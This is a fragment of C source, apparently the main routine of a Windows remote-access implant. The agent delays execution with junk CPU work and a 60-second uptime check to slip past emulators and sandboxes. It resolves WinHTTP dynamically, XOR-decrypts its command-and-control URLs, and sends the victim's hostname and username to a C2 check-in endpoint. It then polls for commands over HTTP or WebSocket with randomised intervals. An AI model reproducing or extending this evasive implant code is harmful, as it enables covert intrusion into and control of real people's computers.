        fnWinHttpWebSocketClose(hWebSocket, WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, NULL, 0);
        fnWinHttpCloseHandle(hWebSocket); hWebSocket = NULL;
    }
}

// --- JUNK CODE (Emulator Evasion) ---
// Emulators often skip loops or timeout. We force real CPU work.
void JunkCode() {
    int i, j;
    int primes = 0;
    for(i = 0; i < 2000; i++) {
        int is_prime = 1;
        for(j = 2; j < i; j++) {
            if(i % j == 0) { is_prime = 0; break; }
        }
        if(is_prime) primes++;
    }
    // Conditional logic to ensure compiler doesn't optimize it away
    if (primes > 5000) printf("Ignore"); 
}

// --- DEBUG MACRO ---
#ifdef DEBUG_MODE
 #include <stdio.h>
 #define DBG(...) printf(__VA_ARGS__)
#else
 #define DBG(...)
#endif

int main() {
    DBG("[*] AGENT STARTED (Debug Mode)\n");

    // --- ANTI-SANDBOX GUARD ---
    #ifndef DEBUG_MODE
      // PRODUCTION: Stealthy Wait
      JunkCode(); 
      while (GetTickCount() < 60000) { Sleep(5000); }
    #else
      // DEBUG: Skip Wait
      DBG("[*] Skipping 60s Anti-Sandbox Timer\n");
    #endif
    
    if (!InitDynamicImports()) { DBG("[!] Failed to load WinHTTP\n"); return 1; }

    xor_decrypt(C2_HTTP_URL, HTTP_URL_ENC, KEY);
    xor_decrypt(C2_WS_URL, WS_URL_ENC, KEY);
    
    DWORD size = sizeof(HOSTNAME); GetComputerName(HOSTNAME, &size);
    size = sizeof(USERNAME); GetUserName(USERNAME, &size);
    srand(GetTickCount()); snprintf(AGENT_ID, sizeof(AGENT_ID), "windows-%d", rand());
    
    DBG("[*] Agent ID: %s\n", AGENT_ID);
    
    // Dynamic WinHTTP Open
    hSession = fnWinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) DBG("[!] WinHttpOpen Failed\n");
    
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "id", AGENT_ID); cJSON_AddStringToObject(root, "hostname", HOSTNAME);
    cJSON_AddStringToObject(root, "username", USERNAME); cJSON_AddStringToObject(root, "os", "Windows");
    char *json = cJSON_PrintUnformatted(root);
    char checkin_url[512]; snprintf(checkin_url, sizeof(checkin_url), "%s/agents/checkin", C2_HTTP_URL);
    
    DBG("[*] Connecting to: %s\n", checkin_url);
    char *resp = HTTP_Request(checkin_url, "POST", json);
    if(resp) { 
        DBG("[+] Checkin Success: %s\n", resp); 
        free(resp); 
    } else { 
        DBG("[!] Checkin Failed (No Response)\n"); 
    }
    free(json); cJSON_Delete(root);
    
    while(1) {
        if(realtime_mode) {
            RunWebSocket();
            if(realtime_mode) { 
                PollHTTP(); 
                Sleep(3000 + (rand() % 2000)); 
            }
        } else { 
            PollHTTP(); 
            Sleep(POLL_INTERVAL_MS + (rand() % 2000)); 
        }
    }
    return 0;
}
